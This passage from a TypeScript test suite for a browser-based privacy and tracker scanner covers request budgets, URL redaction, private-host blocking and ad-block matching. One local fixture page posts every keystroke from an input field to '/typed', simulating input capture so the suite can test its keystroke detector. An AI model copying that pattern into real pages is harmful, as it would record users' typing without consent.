  for (let index = 0; index < MAX_RECORDED_REQUESTS; index += 1) {
    assert.equal(recordBudget.allowRecordedRequest(), true);
  }
  assert.equal(recordBudget.allowRecordedRequest(), false);
  assert.equal(recordWarnings.list.length, 1);
});

test("ScanRequestBudget can release skipped recorded requests", () => {
  const warnings = new ScanWarningCollector();
  const budget = new ScanRequestBudget(warnings, 1);

  assert.equal(budget.allowRecordedRequest(), true);
  budget.releaseRecordedRequest();
  assert.equal(budget.allowRecordedRequest(), true);
  assert.deepEqual(warnings.list, []);
});

test("ScanRequestBudget exposes its request-capture loss without target data", () => {
  const budget = new ScanRequestBudget(new ScanWarningCollector(), 1);
  assert.deepEqual(budget.getDiagnostics(), {
    name: "request-capture",
    family: "requests",
    captureLoss: false,
    captureLossCount: 0
  });
  assert.equal(budget.allowRoutedHttpRequest(), true);
  assert.equal(budget.allowRoutedHttpRequest(), false);
  assert.deepEqual(budget.getDiagnostics(), {
    name: "request-capture",
    family: "requests",
    captureLoss: true,
    captureLossCount: 1
  });
});

test("ScanRequestBudget can defer its legacy warning until a retained evidence boundary", () => {
  const warnings = new ScanWarningCollector();
  const budget = new ScanRequestBudget(warnings, 1, true);
  assert.equal(budget.allowRoutedHttpRequest(), true);
  assert.equal(budget.allowRoutedHttpRequest(), false);
  assert.deepEqual(warnings.list, []);
  assert.equal(budget.getDiagnostics().captureLossCount, 1);

  budget.emitCaptureLossWarning();
  budget.emitCaptureLossWarning();
  assert.deepEqual(warnings.list, ["The scan stopped recording or loading additional requests after 1 requests."]);
});

test("retained scanner diagnostics subtract reload loss while keeping later active-probe loss", () => {
  const withGpcWorkerLoss = (counters: Parameters<typeof gpcWorkerCaptureLossCount>[0]) => ({
    ...counters,
    captureLossCount: gpcWorkerCaptureLossCount(counters)
  });
  const snapshot = (input: {
    invalid: number;
    trafficLoss: number;
    transactions: number;
    uniqueTargets: number;
    responseBytes: number;
    responseLoss: number;
    uploadBytes: number;
    uploadLoss: number;
    requestLoss: number;
    constructedDedicated: number;
    constructedShared: number;
    observedDedicated: number;
    attachedDedicated: number;
    attachedNested: number;
    attachedShared: number;
    verified: number;
    unverifiedAttached: number;
  }): ScanEvidenceDiagnostics => ({
    proxy: {
      invalidUpstreamResponseCount: input.invalid,
      trafficBudget: {
        name: "proxy-traffic",
        family: "requests",
        transactionLimit: 100,
        transactionsSeen: input.transactions,
        uniqueTargetLimit: 100,
        uniqueTargetsSeen: input.uniqueTargets,
        captureLoss: input.trafficLoss > 0
          ? {
              family: "requests",
              phaseId: null,
              kind: "cap",
              count: input.trafficLoss,
              detail: "proxy-traffic"
            }
          : null
      },
      responseByteBudget: {
        name: "response-bytes",
        family: "requests",
        limitBytes: 100,
        forwardedBytes: input.responseBytes,
        remainingBytes: 100 - input.responseBytes,
        limitReached: input.responseBytes >= 100,
        captureLoss: input.responseLoss > 0
          ? {
              family: "requests",
              phaseId: null,
              kind: "cap",
              count: input.responseLoss,
              detail: "response-bytes"
            }
          : null
      },
      uploadByteBudget: {
        name: "request-upload",
        family: "requests",
        limitBytes: 100,
        forwardedBytes: input.uploadBytes,
        remainingBytes: 100 - input.uploadBytes,
        limitReached: input.uploadBytes >= 100,
        captureLoss: input.uploadLoss > 0
          ? {
              family: "requests",
              phaseId: null,
              kind: "cap",
              count: input.uploadLoss,
              detail: "request-upload"
            }
          : null
      }
    },
    requestCapture: {
      name: "request-capture",
      family: "requests",
      captureLoss: input.requestLoss > 0,
      captureLossCount: input.requestLoss
    },
    gpcWorker: {
      diagnostics: withGpcWorkerLoss({
        dedicatedWorkerConstructionCount: input.constructedDedicated,
        sharedWorkerConstructionCount: input.constructedShared,
        observedDedicatedWorkerCount: input.observedDedicated,
        attachedDedicatedWorkerCount: input.attachedDedicated,
        attachedNestedDedicatedWorkerCount: input.attachedNested,
        attachedSharedWorkerCount: input.attachedShared,
        verifiedWorkerCount: input.verified,
        unverifiedAttachedWorkerCount: input.unverifiedAttached
      })
    }
  });

  const before = snapshot({
    invalid: 1,
    trafficLoss: 1,
    transactions: 10,
    uniqueTargets: 2,
    responseBytes: 20,
    responseLoss: 1,
    uploadBytes: 5,
    uploadLoss: 0,
    requestLoss: 1,
    constructedDedicated: 2,
    constructedShared: 1,
    observedDedicated: 2,
    attachedDedicated: 1,
    attachedNested: 0,
    attachedShared: 0,
    verified: 1,
    unverifiedAttached: 0
  });
  const after = snapshot({
    invalid: 4,
    trafficLoss: 4,
    transactions: 30,
    uniqueTargets: 5,
    responseBytes: 60,
    responseLoss: 3,
    uploadBytes: 20,
    uploadLoss: 2,
    requestLoss: 5,
    constructedDedicated: 4,
    constructedShared: 2,
    observedDedicated: 5,
    attachedDedicated: 2,
    attachedNested: 1,
    attachedShared: 0,
    verified: 1,
    unverifiedAttached: 1
  });
  const final = snapshot({
    invalid: 6,
    trafficLoss: 5,
    transactions: 35,
    uniqueTargets: 6,
    responseBytes: 70,
    responseLoss: 5,
    uploadBytes: 25,
    uploadLoss: 2,
    requestLoss: 8,
    constructedDedicated: 5,
    constructedShared: 2,
    observedDedicated: 7,
    attachedDedicated: 3,
    attachedNested: 2,
    attachedShared: 0,
    verified: 2,
    unverifiedAttached: 1
  });

  const retained = retainedScanEvidenceDiagnostics(final, { before, after });
  assert.equal(retained.proxy.invalidUpstreamResponseCount, 3);
  assert.equal(retained.proxy.trafficBudget.transactionsSeen, 15);
  assert.equal(retained.proxy.trafficBudget.uniqueTargetsSeen, 3);
  assert.equal(retained.proxy.trafficBudget.captureLoss?.count, 2);
  assert.equal(retained.proxy.responseByteBudget.forwardedBytes, 30);
  assert.equal(retained.proxy.responseByteBudget.captureLoss?.count, 3);
  assert.equal(retained.proxy.uploadByteBudget.forwardedBytes, 10);
  assert.equal(retained.proxy.uploadByteBudget.captureLoss, null);
  assert.deepEqual(retained.requestCapture, {
    name: "request-capture",
    family: "requests",
    captureLoss: true,
    captureLossCount: 4
  });
  // Retained raw counters bracket the excluded interval independently, then
  // the loss is recomputed through the shared definition: worker constructions
  // and attaches that happened only inside the excluded reload disappear
  // together instead of leaving a phantom construction-minus-attach gap.
  assert.deepEqual(retained.gpcWorker, {
    diagnostics: {
      dedicatedWorkerConstructionCount: 3,
      sharedWorkerConstructionCount: 1,
      observedDedicatedWorkerCount: 4,
      attachedDedicatedWorkerCount: 2,
      attachedNestedDedicatedWorkerCount: 1,
      attachedSharedWorkerCount: 0,
      verifiedWorkerCount: 2,
      unverifiedAttachedWorkerCount: 0,
      captureLossCount: 3
    }
  });
});

test("phase-aware single-visit facts travel in an explicit envelope while the v1 wire stays byte-identical", () => {
  let now = 1_000;
  const kernel = new MeasurementKernel<object>(1_000, () => now);
  const passiveRequest = {};
  const probeRequest = {};
  const passivePhaseId = kernel.beginPhase("passive-load");
  kernel.tagRequest(passiveRequest);
  now = 1_100;
  const probePhaseId = kernel.beginPhase("active-probe");
  kernel.tagRequest(probeRequest);
  kernel.setDetector("fingerprint-heuristics", "complete", { phaseId: passivePhaseId });
  kernel.setDetector("keystroke-exfiltration", "complete", { phaseId: probePhaseId });
  kernel.setDetector("cname-uncloaking", "complete", { phaseId: passivePhaseId });
  kernel.setDetector("pixel-events", "complete", { phaseId: passivePhaseId });
  kernel.setDetector("consent-banner", "skipped", { reason: "probe-disabled" });
  kernel.setDetector("privacy-policy", "skipped", { reason: "probe-disabled" });
  kernel.exhaustBudget({ name: "request-upload", family: "requests", phaseId: null, count: 2 });
  now = 1_200;
  const qualityFacts = kernel.qualityFacts({ status: 200, botWallTitleMatched: false, navigationSettled: true });
  const finished = kernel.finish();

  const conditions = buildScanConditions({
    profile: "node-playwright",
    requestedUrl: "https://example.com/",
    finalUrl: "https://example.com/",
    scannedAt: new Date(0).toISOString(),
    chromiumVersion: "Chromium/126",
    userAgent: "test agent",
    viewport: { width: 1440, height: 980, isMobile: false },
    gpcEnabled: true,
    consentMode: "observe"
  });
  const request = {
    id: 1,
    url: "https://example.com/",
    domain: "example.com",
    method: "GET",
    resourceType: "document",
    status: 200,
    thirdParty: false,
    tracker: null,
    startedAtMs: 0
  };
  const result = buildScanResult({
    pageTitle: "Example",
    status: 200,
    durationMs: 200,
    firstPartyDomain: "example.com",
    conditions,
    requests: [request],
    cookies: [],
    storage: [],
    fingerprintEvents: [],
    screenshot: null,
    warnings: []
  });
  const before = JSON.stringify(result);

  const envelope = createNodeScanMeasurementEnvelope(result, {
    measurement: { phases: finished.phases, detectors: finished.detectors, qualityFacts },
    evidence: {
      requests: [
        { ...request, phaseId: kernel.phaseForRequest(passiveRequest)! },
        { ...request, id: 2, startedAtMs: 100, phaseId: kernel.phaseForRequest(probeRequest)! }
      ],
      cookieMutations: [],
      cookiesFinal: [],
      storageMutations: [],
      storageFinal: [],
      fingerprintEvents: [],
      fingerprintDetections: [],
      cnameCloaks: [],
      pixelEvents: []
    },
    verificationFacts: {
      gpc: {
        method: "gpc-header-readback@1",
        header: "confirmed-present",
        jsSignal: "confirmed-true",
        observedOn: "first-party-navigation",
        phaseId: passivePhaseId
      },
      shields: {
        method: "shields-engine-status@1",
        engineLoaded: false,
        applied: false,
        requestsEvaluated: 0,
        requestsMatched: 0,
        requestsActuallyBlocked: 0,
        phaseId: passivePhaseId
      }
    },
    emissionInputs: {
      startedAt: new Date(0).toISOString(),
      requestedUrl: "https://example.com/",
      observedUrl: "https://example.com/",
      conditions: {
        gpc: true,
        shields: "classification",
        consent: "observe",
        device: { kind: "desktop", viewport: { width: 1440, height: 980, isMobile: false } },
        probes: { keystroke: true, policyVisit: true },
        locale: "en-US",
        language: "en-US",
        timezone: "UTC",
        egress: { label: "test" },
        browser: { name: "chromium", version: "126.0.0.0" },
        headless: true,
        automation: "playwright-chromium"
      },
      adblockEngineLoaded: false,
      pageTitle: "Example",
      durationMs: 200,
      warnings: [],
      screenshot: null
    }
  });

  assert.equal(envelope.result, result);
  assert.equal(JSON.stringify(result), before);
  assert.equal(result.schemaVersion, 1);
  assert.equal(Object.prototype.hasOwnProperty.call(result, "measurement"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(result, "phases"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(result, "verificationFacts"), false);

  const measurement = envelope.measurement;
  assert.deepEqual(measurement.measurement.phases, [
    { phaseId: 0, kind: "passive-load", startedAtMs: 0, endedAtMs: 100 },
    { phaseId: 1, kind: "active-probe", startedAtMs: 100, endedAtMs: 200 }
  ]);
  assert.deepEqual(measurement.evidence.requests.map((item) => item.phaseId), [0, 1]);
  assert.deepEqual(measurement.measurement.qualityFacts.captureLoss, [
    { family: "requests", phaseId: null, kind: "cap", count: 2, detail: "request-upload" }
  ]);
  assert.equal(measurement.measurement.detectors["consent-banner"].status, "skipped");
  assert.deepEqual(measurement.verificationFacts.gpc, {
    method: "gpc-header-readback@1",
    header: "confirmed-present",
    jsSignal: "confirmed-true",
    observedOn: "first-party-navigation",
    phaseId: 0
  });

  const copiedEnvelope = { ...envelope, result: { ...envelope.result } };
  assert.deepEqual(copiedEnvelope.measurement, envelope.measurement);
  assert.equal(copiedEnvelope.measurement.measurement.phases[0].endedAtMs, 100);
  assert.equal(copiedEnvelope.measurement.verificationFacts.gpc.jsSignal, "confirmed-true");
});

test("ScanNetworkRecorder keeps raw evidence ephemeral until the post-classification build seam", () => {
  const matchedDomains: string[] = [];
  const recorder = new ScanNetworkRecorder({
    firstPartyHostname: "example.com",
    warnings: new ScanWarningCollector(),
    trackerMatcher: (domain) => {
      matchedDomains.push(domain);
      return {
        domain,
        entity: "Example Tracker",
        category: "analytics",
        confidence: "curated"
      };
    }
  });
  const request = {
    url: () => "https://a8f3c9d2e1b4f6a7.tracker.example.net/patients/anna?token=secret",
    method: () => "GET",
    resourceType: () => "script"
  };

  recorder.recordRequest(request, 1);
  const records = recorder.publicRecords("example.com");

  assert.equal(records[0].url.includes("anna?token=secret"), true);
  assert.equal(records[0].tracker?.entity, "Example Tracker");
  assert.deepEqual(matchedDomains, [
    "a8f3c9d2e1b4f6a7.tracker.example.net",
    "a8f3c9d2e1b4f6a7.tracker.example.net"
  ]);
});

test("ScanNetworkRecorder admits a slot before reading hostile request strings", () => {
  const warnings = new ScanWarningCollector();
  const recorder = new ScanNetworkRecorder({
    firstPartyHostname: "example.com",
    warnings,
    maxRequests: 0
  });
  let urlReads = 0;
  recorder.recordRequest({
    url: () => {
      urlReads += 1;
      throw new Error("request URL must not be read after the cap");
    },
    method: () => "GET",
    resourceType: () => "script"
  }, 1);

  assert.equal(urlReads, 0);
  assert.deepEqual(recorder.publicRecords("example.com"), []);
  assert.equal(recorder.requestBudget.getDiagnostics().captureLossCount, 1);
});

test("ScanNetworkRecorder rejects overlong URLs before parsing and releases the slot", () => {
  let trackerCalls = 0;
  const recorder = new ScanNetworkRecorder({
    firstPartyHostname: "example.com",
    warnings: new ScanWarningCollector(),
    maxRequests: 1,
    trackerMatcher: () => {
      trackerCalls += 1;
      return null;
    }
  });
  recorder.recordRequest({
    url: () => `https://tracker.example/${"x".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}`,
    method: () => "GET",
    resourceType: () => "script"
  }, 1);
  recorder.recordRequest({
    url: () => "https://tracker.example/ok",
    method: () => "GET",
    resourceType: () => "script"
  }, 2);

  const records = recorder.publicRecords("example.com");
  assert.equal(records.length, 1);
  assert.equal(records[0].url, "https://tracker.example/ok");
  assert.equal(trackerCalls, 2, "valid request is classified at record and public projection seams only");
});

test("ScanWarningCollector limits noisy non-HTTP request examples", () => {
  const warnings = new ScanWarningCollector();
  const attempts = NON_HTTP_WARNING_EXAMPLE_LIMIT + 3;

  for (let index = 0; index < attempts; index += 1) {
    warnings.addNonHttpRequest(`blob:https://example.com/${index}?token=secret`);
  }

  // Non-HTTP input has no public URL shape under redaction-v2. Every example
  // collapses to one fixed marker instead of retaining blob paths.
  assert.deepEqual(warnings.list, ["Blocked a non-HTTP(S) request: {invalid-url}"]);
  assert.equal(warnings.list.some((warning) => warning.includes("secret")), false);
});

test("ScanWarningCollector drops exact-duplicate warnings", () => {
  const warnings = new ScanWarningCollector(["initial warning"]);

  warnings.add("initial warning");
  warnings.add("second warning");
  warnings.add("second warning");

  assert.deepEqual(warnings.list, ["initial warning", "second warning"]);
});

test("ScanWarningCollector dedupes and caps unverified-request examples", () => {
  const warnings = new ScanWarningCollector();

  // Retries of the same URL (different query strings) collapse after redaction.
  warnings.addUnverifiedRequest("https://blocked.example.com/pixel?attempt=1");
  warnings.addUnverifiedRequest("https://blocked.example.com/pixel?attempt=2");
  assert.deepEqual(warnings.list, ["Blocked a request that could not be verified as public: https://{label}.example.com/{seg}"]);

  for (let index = 0; index < NON_HTTP_WARNING_EXAMPLE_LIMIT + 3; index += 1) {
    warnings.addUnverifiedRequest(`https://blocked-${index}.com/asset?token=secret`);
  }

  assert.equal(warnings.list.length, NON_HTTP_WARNING_EXAMPLE_LIMIT + 1);
  assert.equal(
    warnings.list.at(-1),
    `Blocked additional requests that could not be verified as public. Only the first ${NON_HTTP_WARNING_EXAMPLE_LIMIT} examples are shown.`
  );
  assert.equal(warnings.list.some((warning) => warning.includes("secret")), false);
});

test("decideRoutedRequest aborts non-HTTP requests before public host verification", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  let verifierCalls = 0;

  const decision = await decideRoutedRequest({
    request: routeRequest({ url: "blob:https://example.com/asset?token=secret" }),
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks: new Map(),
    verifyPublicUrl: async () => {
      verifierCalls += 1;
    }
  });

  assert.deepEqual(decision, { action: "abort", blockedByShields: false });
  assert.equal(verifierCalls, 0);
  assert.deepEqual(warnings.list, ["Blocked a non-HTTP(S) request: {invalid-url}"]);
});

test("decideRoutedRequest aborts after the routed request cap", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings, 0);
  let verifierCalls = 0;

  const decision = await decideRoutedRequest({
    request: routeRequest({ url: "https://cdn.example.com/app.js" }),
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks: new Map(),
    verifyPublicUrl: async () => {
      verifierCalls += 1;
    }
  });

  assert.deepEqual(decision, { action: "abort", blockedByShields: false });
  assert.equal(verifierCalls, 0);
  assert.deepEqual(warnings.list, ["The scan stopped recording or loading additional requests after 0 requests."]);
});

test("decideRoutedRequest aborts requests that fail public host verification", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);

  const decision = await decideRoutedRequest({
    request: routeRequest({ url: "https://metadata.example.com/latest?token=secret" }),
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks: new Map(),
    verifyPublicUrl: async () => {
      throw new Error("resolved to a private address");
    }
  });

  assert.deepEqual(decision, { action: "abort", blockedByShields: false });
  assert.deepEqual(warnings.list, ["Blocked a request that could not be verified as public: https://{label}.example.com/{seg}"]);
});

test("decideRoutedRequest retries a public host check after a transient failure", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  let verifierCalls = 0;

  const options = {
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks,
    verifyPublicUrl: async () => {
      verifierCalls += 1;
      if (verifierCalls === 1) throw new Error("transient DNS failure");
    }
  };

  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({ url: "https://cdn.example.com/app.js" })
    }),
    { action: "abort", blockedByShields: false }
  );
  assert.equal(publicHostChecks.size, 0);

  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({ url: "https://cdn.example.com/style.css", resourceType: "stylesheet" })
    }),
    { action: "continue", blockedByShields: false }
  );
  assert.equal(verifierCalls, 2);
  assert.equal(publicHostChecks.size, 1);
});

test("decideRoutedRequest deduplicates in-flight checks and retains successful checks", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  let verifierCalls = 0;
  let releaseVerifier: () => void = () => {
    assert.fail("host verification did not start");
  };
  const verifierBlocked = new Promise<void>((resolve) => {
    releaseVerifier = resolve;
  });

  const options = {
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks,
    verifyPublicUrl: async () => {
      verifierCalls += 1;
      await verifierBlocked;
    }
  };

  const scriptDecision = decideRoutedRequest({
    ...options,
    request: routeRequest({ url: "https://cdn.example.com/app.js" })
  });
  const styleDecision = decideRoutedRequest({
    ...options,
    request: routeRequest({ url: "https://cdn.example.com/style.css", resourceType: "stylesheet" })
  });

  assert.equal(verifierCalls, 1);
  assert.equal(publicHostChecks.size, 1);
  releaseVerifier();

  assert.deepEqual(
    await Promise.all([scriptDecision, styleDecision]),
    [
      { action: "continue", blockedByShields: false },
      { action: "continue", blockedByShields: false }
    ]
  );
  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({ url: "https://cdn.example.com/image.png", resourceType: "image" })
    }),
    { action: "continue", blockedByShields: false }
  );

  assert.equal(verifierCalls, 1);
  assert.equal(publicHostChecks.size, 1);
});

test("decideRoutedRequest bounds repeated verification work for a permanently failing host", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  let verifierCalls = 0;
  const options = {
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks,
    verifyPublicUrl: async () => {
      verifierCalls += 1;
      throw new Error("permanent DNS failure");
    }
  };

  for (let request = 0; request < 10; request += 1) {
    assert.deepEqual(
      await decideRoutedRequest({
        ...options,
        request: routeRequest({ url: `https://dead.example.com/asset-${request}.js` })
      }),
      { action: "abort", blockedByShields: false }
    );
  }

  assert.equal(verifierCalls, 2);
  assert.equal(publicHostChecks.size, 1);
});

test("decideRoutedRequest aborts Shields-blocked subresources but not top-level navigations", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  let engineCalls = 0;
  const adblockEngine = {
    check: () => {
      throw new Error("live routed requests must use method-aware matching");
    },
    checkWithMethod: (url: string, sourceUrl: string, requestType: string, method: string) => {
      engineCalls += 1;
      assert.equal(url.startsWith("https://ads.example/"), true);
      assert.equal(sourceUrl, "https://example.com/");
      assert.equal(requestType, "script");
      assert.equal(method, "POST");
      return true;
    }
  };

  assert.deepEqual(
    await decideRoutedRequest({
      request: routeRequest({ url: "https://ads.example/pixel.js", method: "post" }),
      page: routePage,
      targetUrl: new URL("https://example.com/"),
      warnings,
      requestBudget,
      publicHostChecks,
      shieldsBlockingEnabled: true,
      adblockEngine,
      verifyPublicUrl: async () => undefined
    }),
    { action: "abort", blockedByShields: true, shieldsMatched: true }
  );

  assert.deepEqual(
    await decideRoutedRequest({
      request: routeRequest({
        url: "https://ads.example/landing",
        navigation: true,
        frame: mainFrame
      }),
      page: routePage,
      targetUrl: new URL("https://example.com/"),
      warnings,
      requestBudget,
      publicHostChecks,
      shieldsBlockingEnabled: true,
      adblockEngine,
      verifyPublicUrl: async () => undefined
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: false }
  );
  assert.equal(engineCalls, 1, "the deliberately exempt main-frame navigation must not be classified");
});

test("decideRoutedRequest captures the redirected document source before awaiting host verification", async () => {
  let frameUrl = "https://final.example/page";
  const redirectedFrame: TestFrame = {
    parentFrame: () => null,
    url: () => frameUrl
  };
  const sources: string[] = [];

  const decision = await decideRoutedRequest({
    request: routeRequest({ url: "https://ads.example/pixel.js", frame: redirectedFrame }),
    page: { mainFrame: () => redirectedFrame },
    targetUrl: new URL("https://submitted.example/"),
    warnings: new ScanWarningCollector(),
    requestBudget: new ScanRequestBudget(new ScanWarningCollector()),
    publicHostChecks: new Map(),
    adblockEngine: {
      checkWithMethod: (_url, sourceUrl) => {
        sources.push(sourceUrl);
        return true;
      }
    },
    verifyPublicUrl: async () => {
      frameUrl = "https://later-navigation.example/";
    }
  });

  assert.deepEqual(decision, { action: "continue", blockedByShields: false, shieldsMatched: true });
  assert.deepEqual(sources, ["https://final.example/page"]);
});

test("decideRoutedRequest uses child documents and parent documents for their respective request types", async () => {
  const parent = testFrame("https://top.example/page");
  const child = testFrame("https://frame.example/embed", parent);
  const inheritedBlankChild = testFrame("about:blank", parent);
  const navigatingChild = testFrame("", parent);
  const page = { mainFrame: () => parent };
  const calls: Array<{ sourceUrl: string; requestType: string }> = [];
  const options = {
    page,
    targetUrl: new URL("https://submitted.example/"),
    warnings: new ScanWarningCollector(),
    requestBudget: new ScanRequestBudget(new ScanWarningCollector()),
    publicHostChecks: new Map<string, Promise<void>>(),
    adblockEngine: {
      checkWithMethod: (_url: string, sourceUrl: string, requestType: string) => {
        calls.push({ sourceUrl, requestType });
        return false;
      }
    },
    verifyPublicUrl: async () => undefined
  };

  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({ url: "https://cdn.example/frame.js", frame: child })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: false }
  );
  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({ url: "https://cdn.example/inherited.png", resourceType: "image", frame: inheritedBlankChild })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: false }
  );
  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({
        url: "https://frame-destination.example/",
        resourceType: "document",
        navigation: true,
        frame: navigatingChild
      })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: false }
  );

  assert.deepEqual(calls, [
    { sourceUrl: "https://frame.example/embed", requestType: "script" },
    { sourceUrl: "https://top.example/page", requestType: "image" },
    // Playwright reports `document` for a navigation in any frame, but
    // adblock-rust separates the top-level `document` from a nested
    // `subdocument`. Typing this iframe navigation `document` evaluated
    // $document and $subdocument rules against the wrong request type on every
    // site that loads a third-party frame.
    { sourceUrl: "https://top.example/page", requestType: "subdocument" }
  ]);
});

test("decideRoutedRequest handles Service Worker and frame-less navigation requests without throwing", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  const sources: string[] = [];
  const adblockEngine = {
    checkWithMethod: (_url: string, sourceUrl: string) => {
      sources.push(sourceUrl);
      return true;
    }
  };
  const options = {
    page: routePage,
    targetUrl: new URL("https://submitted.example/"),
    warnings,
    requestBudget,
    publicHostChecks,
    adblockEngine,
    verifyPublicUrl: async () => undefined
  };

  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({
        url: "https://api.example/worker-fetch",
        resourceType: "fetch",
        frameThrows: true,
        serviceWorkerUrl: "https://example.com/sw.js"
      })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: true }
  );
  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({
        url: "https://api.example/worker-fetch-with-missing-source",
        resourceType: "fetch",
        frameThrows: true,
        serviceWorkerUrl: "https://example.com/sw.js",
        serviceWorkerUrlThrows: true
      })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: true }
  );
  assert.deepEqual(
    await decideRoutedRequest({
      ...options,
      request: routeRequest({
        url: "https://navigation.example/",
        resourceType: "document",
        navigation: true,
        frameThrows: true
      })
    }),
    { action: "continue", blockedByShields: false, shieldsMatched: false }
  );

  assert.deepEqual(
    sources,
    ["https://example.com/sw.js", "https://example.com/"],
    "a missing worker URL falls back to the main document; frame-less navigation makes no engine call"
  );
});

test("HTTP-200 robot pages and unavailable subject collectors fail quality and skip active probes", { timeout: 30_000 }, async () => {
  const upstreamHits: string[] = [];
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    upstreamHits.push(`${host}${request.url ?? "/"}`);

    if (request.url === "/robot-image.gif" || request.url === "/robot-logo.gif") {
      response.writeHead(200, { "content-type": "image/gif" });
      response.end(Buffer.from("R0lGODlhAQABAAAAACw=", "base64"));
      return;
    }
    if (request.url === "/privacy") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Privacy</title><p>Policy must not be visited from a robot wall.</p>");
      return;
    }
    if (request.url === "/consent-click" || request.url === "/typed") {
      response.writeHead(204);
      response.end();
      return;
    }
    if (host === "zillow-error.test") {
      response.writeHead(403, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>Zillow</title>
        <main><h1>Press & Hold</h1>
        ${Array.from({ length: 20 }, (_, index) => `<a href="/privacy-${index}">Privacy</a>`).join("")}
        </main>`);
      return;
    }
    if (host === "policy-cap.test") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>Policy link cap</title>
        <main><p>Ordinary public page with an oversized external footer.</p>
        ${Array.from({ length: 20 }, (_, index) => `<a href="https://outside-${index}.example/privacy">Privacy Policy</a>`).join("")}
        </main>`);
      return;
    }

    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    if (host === "sparse-legitimate.test") {
      response.end("<!doctype html><title>Example Domain</title><p>Small, ordinary public page.</p>");
      return;
    }
    if (host === "collector-unavailable.test") {
      response.end(`<!doctype html>
        <title>Example Domain</title>
        <main>
          <p>Ordinary public page whose subject check is unavailable.</p>
          <a href="/privacy">Privacy</a>
          <button onclick="fetch('/consent-click')">Accept all</button>
          <input oninput="fetch('/typed', { method: 'POST' })">
        </main>`);
      return;
    }
    response.end(`<!doctype html>
      <title>Amazon.com</title>
      <main>
        <h1>Enter the characters you see below</h1>
        <p>Sorry, we just need to make sure you're not a robot.</p>
        <p>For best results, please make sure your browser is accepting cookies.</p>
        <img src="/robot-logo.gif" alt="">
        <img src="/robot-image.gif" alt="">
        <a href="/privacy">Privacy</a>
        <button onclick="fetch('/consent-click')">Accept all</button>
        <input oninput="fetch('/typed', { method: 'POST' })">
      </main>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const options = {
    publicUrlAlreadyVerified: true,
    verifyPublicUrl: async () => undefined,
    resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 as const }],
    connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
    resolveCnameChain: async () => []
  };

  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      {
        url: "http://amazon-soft-block.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      options
    );

    assert.equal(result.summary.status, 200);
    assert.equal(result.summary.totalRequests, 3);
    assert.equal(result.warnings.includes(SUSPECTED_CHALLENGE_OR_SOFT_BLOCK_WARNING), true);
    assert.equal(result.consentInteraction, undefined, "the interstitial's decoy consent control must not be clicked");
    assert.equal(measurement.measurement.qualityFacts.botWallTitleMatched, true);
    assert.deepEqual(measurement.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(measurement.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(measurement.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "skipped",
      reason: "load-failed"
    });
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/privacy")), false);
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/consent-click")), false);
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/typed")), false);
    assert.equal(
      measurement.measurement.qualityFacts.captureLoss.some(
